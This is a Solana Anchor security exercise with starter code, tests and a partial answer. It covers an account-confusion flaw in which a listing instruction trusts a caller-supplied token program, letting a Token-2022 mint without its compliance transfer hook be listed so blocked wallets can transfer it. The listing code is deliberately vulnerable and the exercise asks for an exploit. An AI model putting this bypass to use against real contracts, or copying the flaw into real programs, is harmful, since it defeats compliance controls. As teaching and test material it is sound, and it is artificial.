# Problem 1320: Token Program Mismatch Bypasses the Transfer Hook

- **Difficulty:** Hard
- **Topics:** Anchor, Token-2022 transfer hook, `Interface<TokenInterface>`, `mint::token_program`, account confusion, exploit and fix, LiteSVM
- **Source:** Original. Read [`transfer_hook` extension](https://docs.rs/spl-token-2022-interface/2.1.0/spl_token_2022_interface/extension/transfer_hook/index.html),
  [Anchor: account constraints (`mint::token_program`)](https://www.anchor-lang.com/docs/references/account-constraints)
  and [`spl-transfer-hook-interface`](https://docs.rs/spl-transfer-hook-interface/2.1.0/spl_transfer_hook_interface/).

## Real-world context

**From security reviews:** Neodyme's write-up of common Solana pitfalls covers owner and signer checks, overflows and casts, arbitrary invokes and account confusion ([Neodyme: Solana common pitfalls](https://neodyme.io/en/blog/solana_common_pitfalls)).

A program that is handed both a mint and a token program must make sure the two belong together.
In a review, any decision that follows an account the caller supplied (here the token program)
instead of an account the chain vouches for (here the owner of the mint) is account confusion, and
with Token-2022 the cost is that extensions such as the transfer hook silently stop applying.

## Problem

A launchpad lists collateral mints. Listing is **permissionless**: any `lister` can list any mint
once, at a PDA `Listing { mint, token_program, lister }` with seeds `[b"listing", mint]`. The
launchpad has a compliance policy: every transfer of listed collateral must be screened against a
blocklist, and the screening is done by a **transfer hook** that this same program implements.

- `Market { admin }` (seeds `[b"market"]`) and `block_wallet(wallet)` (admin only) maintain the
  blocklist: `Blocked { wallet }` at seeds `[b"blocked", wallet]`.
- `transfer_hook` is the hook. Token-2022 calls it on every `transfer_checked` of a mint whose
  TransferHook extension names this program, and it rejects the transfer with
  `PolicyError::WalletBlocked` when the transfer's authority is blocked. The given code and the
  `initialize_extra_account_meta_list` instruction wire it up correctly: do not change them.
- The listing policy: a **Token-2022 mint** may be listed only if its TransferHook extension names
  this program (`PolicyError::MissingComplianceHook` otherwise); a legacy SPL Token mint cannot
  carry extensions and is listed as it is.

`list_collateral` receives the `mint` and the `token_program` the lister names. The starter
applies the Token-2022 rule when the passed token program **is** Token-2022. The program has two
listing instructions: `list_collateral_v1`, the first release that old clients still call, and
`list_collateral`, its replacement; both have the same flaw. Your job has two parts.

1. **Exploit.** Write `attacker::attack`: the instruction of a lister that gets a Token-2022 mint
   **without** the screening hook listed, through the instruction named by `target`
   (`Target::V1` is `list_collateral_v1`, `Target::Current` is `list_collateral`). The tests then show
   that a blocked wallet moves the listed mint freely, while the hook stops it on a screened mint.
2. **Fix.** Make `list_collateral` refuse a `token_program` that is not the owner of the mint. The
   refusal may come from Anchor's `mint::token_program` constraint (`ConstraintMintTokenProgram`)
   or from your own check that ends in `PolicyError::MissingComplianceHook`. Leave
   `list_collateral_v1` as it is: it is the frozen copy that the exploit test uses.

The tests run real transactions, including real Token-2022 transfers that invoke the hook, in
[LiteSVM](https://docs.rs/litesvm/0.18.4/litesvm/struct.LiteSVM.html).

## Examples

```text
screened Token-2022 mint (hook = this program), token_program = Token-2022   -> listed
legacy mint, token_program = legacy                                          -> listed
unscreened Token-2022 mint, token_program = Token-2022       -> MissingComplianceHook (6000)
unscreened Token-2022 mint, token_program = legacy  -> listed by the starter (the exploit);
                                                       after the fix: rejected, nothing is listed

blocked wallet transfers the screened mint    -> the hook fails the transfer with WalletBlocked (6001)
blocked wallet transfers the unscreened mint  -> succeeds: its hook never runs
```

## Constraints

- Decide from the account the chain vouches for: the owner of the mint account.
- Do not change `list_collateral_v1`, the hook, the account structs' fields, the instruction
  signatures or the tests.

## Hints

1. `InterfaceAccount<Mint>` accepts a mint owned by either token program, and
   `Interface<TokenInterface>` accepts either token program: nothing connects the two.
2. `#[account(mint::token_program = token_program)]` on the `mint` field checks `mint.owner == token_program`.
3. For `attack`, the unscreened mint is a Token-2022 mint; the token program you name is the legacy
   one (`anchor_spl::token::ID`).

## Starter code

Write your code in [`anchor/practice/p1320_token_program_mismatch_bypass/src/lib.rs`](../anchor/practice/p1320_token_program_mismatch_bypass/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1320_token_program_mismatch_bypass/Cargo.toml
cargo test -p p1320_token_program_mismatch_bypass_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::system_program::{create_account, CreateAccount};
use anchor_spl::token_2022::spl_token_2022::extension::transfer_hook::TransferHook as TransferHookExtension;
use anchor_spl::token_2022::spl_token_2022::extension::{
    BaseStateWithExtensions, StateWithExtensions,
};
use anchor_spl::token_2022::spl_token_2022::state::Mint as MintState;
use anchor_spl::token_interface::{Mint, TokenInterface};
use spl_discriminator::SplDiscriminate;
use spl_tlv_account_resolution::account::ExtraAccountMeta;
use spl_tlv_account_resolution::seeds::Seed;
use spl_tlv_account_resolution::state::ExtraAccountMetaList;
use spl_transfer_hook_interface::instruction::ExecuteInstruction;

declare_id!("ESDmcFEbTvQNL4FXbPDMSC7VMLrp3hdGd9H75afH1bCi");

#[program]
pub mod p1320_token_program_mismatch_bypass {
    use super::*;

    pub fn init_market(ctx: Context<InitMarket>) -> Result<()> {
        ctx.accounts.market.set_inner(Market {
            admin: ctx.accounts.admin.key(),
        });
        Ok(())
    }

    pub fn block_wallet(ctx: Context<BlockWallet>, wallet: Pubkey) -> Result<()> {
        ctx.accounts.blocked.set_inner(Blocked { wallet });
        Ok(())
    }

    /// Creates the validation account of `mint`: it tells Token-2022 which extra account the hook needs
    /// (the `Blocked` entry of the transfer's authority, at seeds `[b"blocked", authority]`).
    pub fn initialize_extra_account_meta_list(
        ctx: Context<InitializeExtraAccountMetaList>,
    ) -> Result<()> {
        let metas = [ExtraAccountMeta::new_with_seeds(
            &[
                Seed::Literal {
                    bytes: b"blocked".to_vec(),
                },
                Seed::AccountKey { index: 3 },
            ],
            false,
            false,
        )?];
        let size = ExtraAccountMetaList::size_of(metas.len())?;
        let mint = ctx.accounts.mint.key();
        let seeds: &[&[u8]] = &[
            b"extra-account-metas",
            mint.as_ref(),
            &[ctx.bumps.extra_account_meta_list],
        ];
        create_account(
            CpiContext::new_with_signer(
                ctx.accounts.system_program.key(),
                CreateAccount {
                    from: ctx.accounts.payer.to_account_info(),
                    to: ctx.accounts.extra_account_meta_list.to_account_info(),
                },
                &[seeds],
            ),
            Rent::get()?.minimum_balance(size),
            size as u64,
            &crate::ID,
        )?;
        ExtraAccountMetaList::init::<ExecuteInstruction>(
            &mut ctx.accounts.extra_account_meta_list.try_borrow_mut_data()?,
            &metas,
        )?;
        Ok(())
    }

    /// The transfer hook: Token-2022 calls it on every transfer of a mint that names this program.
    #[instruction(discriminator = ExecuteInstruction::SPL_DISCRIMINATOR_SLICE)]
    pub fn transfer_hook(ctx: Context<TransferHook>, _amount: u64) -> Result<()> {
        let authority = ctx.accounts.authority.key();
        let blocked = &ctx.accounts.blocked;
        let expected =
            Pubkey::find_program_address(&[b"blocked", authority.as_ref()], &crate::ID).0;
        require_keys_eq!(blocked.key(), expected, PolicyError::WrongBlockedAccount);
        let is_listed = blocked.owner == &crate::ID && !blocked.data_is_empty();
        require!(!is_listed, PolicyError::WalletBlocked);
        Ok(())
    }

    /// The first release of the listing instruction. Old clients still call it: do not change it.
    pub fn list_collateral_v1(ctx: Context<ListCollateralV1>) -> Result<()> {
        let a = ctx.accounts;
        if a.token_program.key() == anchor_spl::token_2022::ID {
            require_screened(&a.mint.to_account_info())?;
        }
        a.listing.set_inner(Listing {
            mint: a.mint.key(),
            token_program: a.token_program.key(),
            lister: a.lister.key(),
        });
        Ok(())
    }

    pub fn list_collateral(ctx: Context<ListCollateral>) -> Result<()> {
        let a = ctx.accounts;
        if a.token_program.key() == anchor_spl::token_2022::ID {
            require_screened(&a.mint.to_account_info())?;
        }
        a.listing.set_inner(Listing {
            mint: a.mint.key(),
            token_program: a.token_program.key(),
            lister: a.lister.key(),
        });
        Ok(())
    }
}

/// The compliance rule for a Token-2022 mint: its TransferHook extension names this program.
fn require_screened(mint: &AccountInfo) -> Result<()> {
    let data = mint.try_borrow_data()?;
    let state = StateWithExtensions::<MintState>::unpack(&data)?;
    let hook = state
        .get_extension::<TransferHookExtension>()
        .ok()
        .and_then(|extension| Option::<Pubkey>::from(extension.program_id));
    require!(hook == Some(crate::ID), PolicyError::MissingComplianceHook);
    Ok(())
}

/// Client-side code of the exploit test. It is not part of the on-chain program.
#[cfg(not(target_os = "solana"))]
pub mod attacker {
    use super::*;
    use anchor_lang::solana_program::instruction::Instruction;
    use anchor_lang::{InstructionData, ToAccountMetas};

    /// Which listing instruction the attack calls.
    #[derive(Clone, Copy, Debug, PartialEq, Eq)]
    pub enum Target {
        /// `list_collateral_v1`, the first release.
        V1,
        /// `list_collateral`, the current instruction.
        Current,
    }

    /// The lister's instruction that gets `mint`, a Token-2022 mint without the screening hook, listed
    /// through the instruction named by `target`.
    pub fn attack(lister: Pubkey, mint: Pubkey, target: Target) -> Instruction {
        todo!("Write your solution here")
    }
}

#[derive(Accounts)]
pub struct InitMarket<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(init, payer = admin, space = 8 + Market::INIT_SPACE, seeds = [b"market"], bump)]
    pub market: Account<'info, Market>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(wallet: Pubkey)]
pub struct BlockWallet<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(seeds = [b"market"], bump, has_one = admin)]
    pub market: Account<'info, Market>,
    #[account(
        init,
        payer = admin,
        space = 8 + Blocked::INIT_SPACE,
        seeds = [b"blocked", wallet.as_ref()],
        bump
    )]
    pub blocked: Account<'info, Blocked>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct InitializeExtraAccountMetaList<'info> {
    #[account(mut)]
    pub payer: Signer<'info>,
    /// CHECK: created here at the PDA the transfer hook interface prescribes for `mint`.
    #[account(mut, seeds = [b"extra-account-metas", mint.key().as_ref()], bump)]
    pub extra_account_meta_list: UncheckedAccount<'info>,
    pub mint: InterfaceAccount<'info, Mint>,
    pub system_program: Program<'info, System>,
}

/// The accounts Token-2022 passes to the hook: source, mint, destination, authority, the validation
/// account, then the extra accounts that the validation account lists.
#[derive(Accounts)]
pub struct TransferHook<'info> {
    /// CHECK: the source token account; the hook does not read it.
    pub source: UncheckedAccount<'info>,
    /// CHECK: the mint; the hook does not read it.
    pub mint: UncheckedAccount<'info>,
    /// CHECK: the destination token account; the hook does not read it.
    pub destination: UncheckedAccount<'info>,
    /// CHECK: the authority of the transfer; its address picks the `Blocked` entry.
    pub authority: UncheckedAccount<'info>,
    /// CHECK: the validation account of this mint.
    #[account(seeds = [b"extra-account-metas", mint.key().as_ref()], bump)]
    pub extra_account_meta_list: UncheckedAccount<'info>,
    /// CHECK: the `Blocked` entry of `authority`, which exists only when the wallet is blocked.
    pub blocked: UncheckedAccount<'info>,
}

/// The accounts of `list_collateral_v1`, the frozen copy.
#[derive(Accounts)]
pub struct ListCollateralV1<'info> {
    #[account(mut)]
    pub lister: Signer<'info>,
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        init,
        payer = lister,
        space = 8 + Listing::INIT_SPACE,
        seeds = [b"listing", mint.key().as_ref()],
        bump
    )]
    pub listing: Account<'info, Listing>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

/// The accounts of `list_collateral`, the instruction to fix.
#[derive(Accounts)]
pub struct ListCollateral<'info> {
    #[account(mut)]
    pub lister: Signer<'info>,
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        init,
        payer = lister,
        space = 8 + Listing::INIT_SPACE,
        seeds = [b"listing", mint.key().as_ref()],
        bump
    )]
    pub listing: Account<'info, Listing>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

#[account]
#[derive(InitSpace)]
pub struct Market {
    pub admin: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct Blocked {
    pub wallet: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct Listing {
    pub mint: Pubkey,
    /// The token program the lister named.
    pub token_program: Pubkey,
    pub lister: Pubkey,
}

#[error_code]
pub enum PolicyError {
    #[msg("a Token-2022 mint must carry the screening hook of this program")]
    MissingComplianceHook,
    #[msg("the wallet is blocked")]
    WalletBlocked,
    #[msg("the extra account is not the blocklist entry of the authority")]
    WrongBlockedAccount,
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use crate::attacker::{attack, Target};
    use anchor_lang::{InstructionData, ToAccountMetas};
    use anchor_spl::associated_token::get_associated_token_address_with_program_id;
    use anchor_spl::associated_token::spl_associated_token_account::instruction::create_associated_token_account;
    use anchor_spl::token::ID as TOKEN;
    use anchor_spl::token_2022::spl_token_2022::extension::transfer_hook;
    use anchor_spl::token_2022::spl_token_2022::extension::{
        ExtensionType, StateWithExtensions as Unpack,
    };
    use anchor_spl::token_2022::spl_token_2022::instruction::{
        initialize_mint2, mint_to, transfer_checked,
    };
    use anchor_spl::token_2022::spl_token_2022::state::Account as TokenState;
    use anchor_spl::token_2022::ID as TOKEN_2022;
    use test_utils::*;

    const SYSTEM: Pubkey = anchor_lang::system_program::ID;

    fn market_address() -> Pubkey {
        Pubkey::find_program_address(&[b"market"], &ID).0
    }

    fn listing_address(mint: &Pubkey) -> Pubkey {
        Pubkey::find_program_address(&[b"listing", mint.as_ref()], &ID).0
    }

    fn blocked_address(wallet: &Pubkey) -> Pubkey {
        Pubkey::find_program_address(&[b"blocked", wallet.as_ref()], &ID).0
    }

    fn validation_address(mint: &Pubkey) -> Pubkey {
        spl_transfer_hook_interface::get_extra_account_metas_address(mint, &ID)
    }

    /// A mint under `token_program`; `hook` names the program of its TransferHook extension.
    fn create_mint(
        svm: &mut LiteSVM,
        payer: &Keypair,
        token_program: Pubkey,
        hook: Option<Pubkey>,
    ) -> Pubkey {
        let mint = Keypair::new();
        let extensions: Vec<ExtensionType> = hook
            .map(|_| ExtensionType::TransferHook)
            .into_iter()
            .collect();
        let space = ExtensionType::try_calculate_account_len::<MintState>(&extensions).unwrap();
        let mut ixs = vec![
            anchor_lang::solana_program::system_instruction::create_account(
                &payer.pubkey(),
                &mint.pubkey(),
                svm.minimum_balance_for_rent_exemption(space),
                space as u64,
                &token_program,
            ),
        ];
        if let Some(program) = hook {
            ixs.push(
                transfer_hook::instruction::initialize(
                    &token_program,
                    &mint.pubkey(),
                    Some(payer.pubkey()),
                    Some(program),
                )
                .unwrap(),
            );
        }
        ixs.push(
            initialize_mint2(&token_program, &mint.pubkey(), &payer.pubkey(), None, 0).unwrap(),
        );
        send(svm, payer, &ixs, &[&mint]).expect("create mint");
        mint.pubkey()
    }

    fn list_ix(lister: &Pubkey, mint: Pubkey, token_program: Pubkey) -> Instruction {
        Instruction {
            program_id: ID,
            accounts: accounts::ListCollateral {
                lister: *lister,
                mint,
                listing: listing_address(&mint),
                token_program,
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            data: instruction::ListCollateral {}.data(),
        }
    }

    /// The transaction failed with one of `accepted`.
    #[track_caller]
    fn assert_rejected(result: &TransactionResult, accepted: &[u32]) {
        let code = custom_error(result);
        assert!(
            code.is_some_and(|c| accepted.contains(&c)),
            "expected one of {accepted:?}, got {code:?} ({:?})",
            instruction_error(result)
        );
    }

    /// The codes of a refused listing: Anchor's constraint error or the program's own policy error.
    fn listing_refusals() -> [u32; 2] {
        [
            anchor_lang::error::ErrorCode::ConstraintMintTokenProgram as u32,
            u32::from(PolicyError::MissingComplianceHook),
        ]
    }

    struct World {
        svm: LiteSVM,
        admin: Keypair,
        /// A Token-2022 mint whose hook is this program.
        screened: Pubkey,
        /// A wallet on the blocklist.
        blocked: Keypair,
        friend: Pubkey,
    }

    fn world() -> World {
        let (mut svm, admin) = test_utils::setup!(ID);
        let init = Instruction {
            program_id: ID,
            accounts: accounts::InitMarket {
                admin: admin.pubkey(),
                market: market_address(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            data: instruction::InitMarket {}.data(),
        };
        send(&mut svm, &admin, &[init], &[]).expect("init_market");
        let screened = create_mint(&mut svm, &admin, TOKEN_2022, Some(ID));
        let validation = Instruction {
            program_id: ID,
            accounts: accounts::InitializeExtraAccountMetaList {
                payer: admin.pubkey(),
                extra_account_meta_list: validation_address(&screened),
                mint: screened,
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            data: instruction::InitializeExtraAccountMetaList {}.data(),
        };
        send(&mut svm, &admin, &[validation], &[]).expect("validation account");
        let blocked = funded_keypair(&mut svm, 5_000_000_000);
        let block = Instruction {
            program_id: ID,
            accounts: accounts::BlockWallet {
                admin: admin.pubkey(),
                market: market_address(),
                blocked: blocked_address(&blocked.pubkey()),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            data: instruction::BlockWallet {
                wallet: blocked.pubkey(),
            }
            .data(),
        };
        send(&mut svm, &admin, &[block], &[]).expect("block_wallet");
        World {
            svm,
            admin,
            screened,
            blocked,
            friend: Pubkey::new_unique(),
        }
    }

    impl World {
        /// A Token-2022 mint without any hook.
        fn unscreened(&mut self) -> Pubkey {
            create_mint(&mut self.svm, &self.admin, TOKEN_2022, None)
        }

        fn list(
            &mut self,
            lister: &Keypair,
            mint: Pubkey,
            token_program: Pubkey,
        ) -> TransactionResult {
            let ix = list_ix(&lister.pubkey(), mint, token_program);
            send(&mut self.svm, lister, &[ix], &[])
        }

        fn run_attack(&mut self, mint: Pubkey, target: Target) -> TransactionResult {
            let lister = funded_keypair(&mut self.svm, 5_000_000_000);
            let ix = attack(lister.pubkey(), mint, target);
            send(&mut self.svm, &lister, &[ix], &[])
        }

        /// The blocked wallet gets `tokens` of `mint` (minted directly: minting runs no hook) and tries to send
        /// them to `friend`.
        fn blocked_transfer(&mut self, mint: Pubkey, tokens: u64) -> TransactionResult {
            let owner = self.blocked.pubkey();
            let mut setup = Vec::new();
            for wallet in [owner, self.friend] {
                setup.push(create_associated_token_account(
                    &self.admin.pubkey(),
                    &wallet,
                    &mint,
                    &TOKEN_2022,
                ));
            }
            let from = get_associated_token_address_with_program_id(&owner, &mint, &TOKEN_2022);
            let to = get_associated_token_address_with_program_id(&self.friend, &mint, &TOKEN_2022);
            setup.push(
                mint_to(&TOKEN_2022, &mint, &from, &self.admin.pubkey(), &[], tokens).unwrap(),
            );
            send(&mut self.svm, &self.admin, &setup, &[]).expect("fund the blocked wallet");
            let mut ix =
                transfer_checked(&TOKEN_2022, &from, &mint, &to, &owner, &[], tokens, 0).unwrap();
            if mint == self.screened {
                // What a client adds for a hook mint: the extra account the validation account asks for
                // (the blocklist entry of the authority), the validation account and the hook program.
                ix.accounts
                    .push(AccountMeta::new_readonly(blocked_address(&owner), false));
                ix.accounts
                    .push(AccountMeta::new_readonly(validation_address(&mint), false));
                ix.accounts.push(AccountMeta::new_readonly(ID, false));
            }
            let payer = Keypair::new();
            self.svm.airdrop(&payer.pubkey(), 1_000_000_000).unwrap();
            send(
                &mut self.svm,
                &payer,
                &[ix],
                &[&self.blocked.insecure_clone()],
            )
        }

        fn token_balance(&self, owner: &Pubkey, mint: &Pubkey) -> u64 {
            let ata = get_associated_token_address_with_program_id(owner, mint, &TOKEN_2022);
            let account = self.svm.get_account(&ata).expect("token account");
            Unpack::<TokenState>::unpack(&account.data)
                .unwrap()
                .base
                .amount
        }

        fn listing(&self, mint: &Pubkey) -> Option<Listing> {
            self.svm
                .get_account(&listing_address(mint))
                .map(|a| Listing::try_deserialize(&mut a.data.as_slice()).expect("a Listing"))
        }
    }

    #[test]
    fn screened_and_legacy_mints_are_listed_and_the_attack_is_not() {
        let mut w = world();
        let lister = funded_keypair(&mut w.svm, 5_000_000_000);
        let screened = w.screened;
        w.list(&lister, screened, TOKEN_2022)
            .expect("a screened Token-2022 mint");
        let listing = w.listing(&screened).expect("listed");
        assert_eq!(
            (listing.mint, listing.token_program, listing.lister),
            (screened, TOKEN_2022, lister.pubkey())
        );
        let legacy = create_mint(&mut w.svm, &w.admin, TOKEN, None);
        w.list(&lister, legacy, TOKEN).expect("a legacy mint");
        assert_eq!(w.listing(&legacy).expect("listed").token_program, TOKEN);

        let unscreened = w.unscreened();
        let result = w.run_attack(unscreened, Target::Current);
        assert_rejected(&result, &listing_refusals());
        assert!(w.listing(&unscreened).is_none());
    }

    #[test]
    fn an_unscreened_mint_under_its_own_program_is_refused() {
        let mut w = world();
        let unscreened = w.unscreened();
        let lister = funded_keypair(&mut w.svm, 5_000_000_000);
        let result = w.list(&lister, unscreened, TOKEN_2022);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(PolicyError::MissingComplianceHook))
        );
        // A mint whose hook names another program is not screened either.
        let other = create_mint(&mut w.svm, &w.admin, TOKEN_2022, Some(Pubkey::new_unique()));
        let result = w.list(&lister, other, TOKEN_2022);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(PolicyError::MissingComplianceHook))
        );
        assert!(w.listing(&unscreened).is_none() && w.listing(&other).is_none());
        // And the legacy token program does not get them past the policy.
        let result = w.run_attack(other, Target::Current);
        assert_rejected(&result, &listing_refusals());
    }

    #[test]
    fn the_attack_lists_an_unscreened_mint_and_its_hook_never_runs() {
        let mut w = world();
        let unscreened = w.unscreened();
        w.run_attack(unscreened, Target::V1)
            .expect("list_collateral_v1 trusts the passed token program");
        let listing = w.listing(&unscreened).expect("listed");
        assert_eq!(listing.mint, unscreened);
        assert_eq!(
            listing.token_program, TOKEN,
            "the listing records the legacy program for a Token-2022 mint"
        );
        // The blocked wallet moves the listed collateral: no hook runs.
        w.blocked_transfer(unscreened, 1_000)
            .expect("an unscreened transfer succeeds");
        assert_eq!(w.token_balance(&w.friend, &unscreened), 1_000);
        // The same wallet cannot move the screened mint: the hook stops it.
        let screened = w.screened;
        let result = w.blocked_transfer(screened, 1_000);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(PolicyError::WalletBlocked))
        );
        assert_eq!(w.token_balance(&w.friend, &screened), 0);
    }

    #[test]
    fn the_fixed_listing_rejects_the_same_attack() {
        let mut w = world();
        let unscreened = w.unscreened();
        let result = w.run_attack(unscreened, Target::Current);
        assert_rejected(&result, &listing_refusals());
        assert!(
            w.listing(&unscreened).is_none(),
            "a refused listing creates nothing"
        );
        // The mint cannot be listed later under the legacy program either.
        let lister = funded_keypair(&mut w.svm, 5_000_000_000);
        let result = w.list(&lister, unscreened, TOKEN);
        assert_rejected(&result, &listing_refusals());
    }

    #[test]
    fn the_hook_lets_honest_wallets_through() {
        let mut w = world();
        let screened = w.screened;
        // A wallet that is not on the blocklist transfers the screened mint.
        let honest = funded_keypair(&mut w.svm, 5_000_000_000);
        let admin_key = w.admin.pubkey();
        let from =
            get_associated_token_address_with_program_id(&honest.pubkey(), &screened, &TOKEN_2022);
        let to = get_associated_token_address_with_program_id(&w.friend, &screened, &TOKEN_2022);
        let setup = [
            create_associated_token_account(&admin_key, &honest.pubkey(), &screened, &TOKEN_2022),
            create_associated_token_account(&admin_key, &w.friend, &screened, &TOKEN_2022),
            mint_to(&TOKEN_2022, &screened, &from, &admin_key, &[], 500).unwrap(),
        ];
        send(&mut w.svm, &w.admin, &setup, &[]).expect("setup");
        let mut ix = transfer_checked(
            &TOKEN_2022,
            &from,
            &screened,
            &to,
            &honest.pubkey(),
            &[],
            200,
            0,
        )
        .unwrap();
        ix.accounts.push(AccountMeta::new_readonly(
            blocked_address(&honest.pubkey()),
            false,
        ));
        ix.accounts.push(AccountMeta::new_readonly(
            validation_address(&screened),
            false,
        ));
        ix.accounts.push(AccountMeta::new_readonly(ID, false));
        send(&mut w.svm, &honest, &[ix], &[]).expect("the hook accepts an honest wallet");
        assert_eq!(w.token_balance(&w.friend, &screened), 200);
        // The exploit does not work on the fixed instruction.
        let unscreened = w.unscreened();
        let result = w.run_attack(unscreened, Target::Current);
        assert_rejected(&result, &listing_refusals());
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** The listing rule "Token-2022 mints need the hook, legacy mints cannot have extensions" is
sound only if the program knows which kind of mint it holds. The starter learned that from
`token_program`, an account the caller picks, instead of from the owner of the mint account. A lister
simply passes the legacy token program together with a Token-2022 mint: the extension check is
skipped, the mint is listed without the screening hook (and with the wrong token program recorded),
and from then on its transfers never reach the hook, so a blocked wallet can move it.

The fix ties the two accounts together with `#[account(mint::token_program = token_program)]`, so
a mint under another token program than the one passed is rejected before the handler runs. Deriving the
kind of mint from `mint.owner` and ignoring the passed program for the decision works as well. Do the
same wherever the program takes a token program next to a mint or a token account
(`token::token_program`, `associated_token::token_program`).

**Rust concepts:** `InterfaceAccount` and `Interface`, the `mint::token_program` constraint,
`StateWithExtensions` and `get_extension`, `OptionalNonZeroPubkey` to `Option<Pubkey>`,
building instructions with `ToAccountMetas`, `#[cfg(not(target_os = "solana"))]` for host-only code.

```rust
use anchor_lang::prelude::*;
use anchor_lang::system_program::{create_account, CreateAccount};
use anchor_spl::token_2022::spl_token_2022::extension::transfer_hook::TransferHook as TransferHookExtension;
use anchor_spl::token_2022::spl_token_2022::extension::{
    BaseStateWithExtensions, StateWithExtensions,
};
use anchor_spl::token_2022::spl_token_2022::state::Mint as MintState;
use anchor_spl::token_interface::{Mint, TokenInterface};
use spl_discriminator::SplDiscriminate;
use spl_tlv_account_resolution::account::ExtraAccountMeta;
use spl_tlv_account_resolution::seeds::Seed;
use spl_tlv_account_resolution::state::ExtraAccountMetaList;
use spl_transfer_hook_interface::instruction::ExecuteInstruction;

declare_id!("ESDmcFEbTvQNL4FXbPDMSC7VMLrp3hdGd9H75afH1bCi");

#[program]
pub mod p1320_token_program_mismatch_bypass {
    use super::*;

    pub fn init_market(ctx: Context<InitMarket>) -> Result<()> {
        ctx.accounts.market.set_inner(Market {
            admin: ctx.accounts.admin.key(),
        });
        Ok(())
    }

    pub fn block_wallet(ctx: Context<BlockWallet>, wallet: Pubkey) -> Result<()> {
        ctx.accounts.blocked.set_inner(Blocked { wallet });
        Ok(())
    }

    /// Creates the validation account of `mint`: it tells Token-2022 which extra account the hook needs
    /// (the `Blocked` entry of the transfer's authority, at seeds `[b"blocked", authority]`).
    pub fn initialize_extra_account_meta_list(
        ctx: Context<InitializeExtraAccountMetaList>,
    ) -> Result<()> {
        let metas = [ExtraAccountMeta::new_with_seeds(
            &[
                Seed::Literal {
                    bytes: b"blocked".to_vec(),
                },
                Seed::AccountKey { index: 3 },
            ],
            false,
            false,
        )?];
        let size = ExtraAccountMetaList::size_of(metas.len())?;
        let mint = ctx.accounts.mint.key();
        let seeds: &[&[u8]] = &[
            b"extra-account-metas",
            mint.as_ref(),
            &[ctx.bumps.extra_account_meta_list],
        ];
        create_account(
            CpiContext::new_with_signer(
                ctx.accounts.system_program.key(),
                CreateAccount {
                    from: ctx.accounts.payer.to_account_info(),
                    to: ctx.accounts.extra_account_meta_list.to_account_info(),
                },
                &[seeds],
            ),
            Rent::get()?.minimum_balance(size),
            size as u64,
            &crate::ID,
        )?;
        ExtraAccountMetaList::init::<ExecuteInstruction>(
            &mut ctx.accounts.extra_account_meta_list.try_borrow_mut_data()?,
            &metas,
        )?;
        Ok(())
    }

    /// The transfer hook: Token-2022 calls it on every transfer of a mint that names this program.
    #[instruction(discriminator = ExecuteInstruction::SPL_DISCRIMINATOR_SLICE)]
    pub fn transfer_hook(ctx: Context<TransferHook>, _amount: u64) -> Result<()> {
        let authority = ctx.accounts.authority.key();
        let blocked = &ctx.accounts.blocked;
        let expected =
            Pubkey::find_program_address(&[b"blocked", authority.as_ref()], &crate::ID).0;
        require_keys_eq!(blocked.key(), expected, PolicyError::WrongBlockedAccount);
        let is_listed = blocked.owner == &crate::ID && !blocked.data_is_empty();
        require!(!is_listed, PolicyError::WalletBlocked);
        Ok(())
    }

    /// The first release of the listing instruction. Old clients still call it: do not change it.
    pub fn list_collateral_v1(ctx: Context<ListCollateralV1>) -> Result<()> {
        let a = ctx.accounts;
        if a.token_program.key() == anchor_spl::token_2022::ID {
            require_screened(&a.mint.to_account_info())?;
        }
        a.listing.set_inner(Listing {
            mint: a.mint.key(),
            token_program: a.token_program.key(),
            lister: a.lister.key(),
        });
        Ok(())
    }

    pub fn list_collateral(ctx: Context<ListCollateral>) -> Result<()> {
        let a = ctx.accounts;
        if a.token_program.key() == anchor_spl::token_2022::ID {
            require_screened(&a.mint.to_account_info())?;
        }
        a.listing.set_inner(Listing {
            mint: a.mint.key(),
            token_program: a.token_program.key(),
            lister: a.lister.key(),
        });
        Ok(())
    }
}

/// The compliance rule for a Token-2022 mint: its TransferHook extension names this program.
fn require_screened(mint: &AccountInfo) -> Result<()> {
    let data = mint.try_borrow_data()?;
    let state = StateWithExtensions::<MintState>::unpack(&data)?;
    let hook = state
        .get_extension::<TransferHookExtension>()
        .ok()
        .and_then(|extension| Option::<Pubkey>::from(extension.program_id));
    require!(hook == Some(crate::ID), PolicyError::MissingComplianceHook);
    Ok(())
}

/// Client-side code of the exploit test. It is not part of the on-chain program.
#[cfg(not(target_os = "solana"))]
pub mod attacker {
    use super::*;
    use anchor_lang::solana_program::instruction::Instruction;
    use anchor_lang::{InstructionData, ToAccountMetas};

    /// Which listing instruction the attack calls.
    #[derive(Clone, Copy, Debug, PartialEq, Eq)]
    pub enum Target {
        /// `list_collateral_v1`, the first release.
        V1,
        /// `list_collateral`, the current instruction.
        Current,
    }

    /// The lister's instruction that gets `mint`, a Token-2022 mint without the screening hook, listed
    /// through the instruction named by `target`.
    pub fn attack(lister: Pubkey, mint: Pubkey, target: Target) -> Instruction {
        let listing = Pubkey::find_program_address(&[b"listing", mint.as_ref()], &crate::ID).0;
        let token_program = anchor_spl::token::ID;
        let system_program = anchor_lang::system_program::ID;
        let (accounts, data) = match target {
            Target::V1 => (
                crate::accounts::ListCollateralV1 {
                    lister,
                    mint,
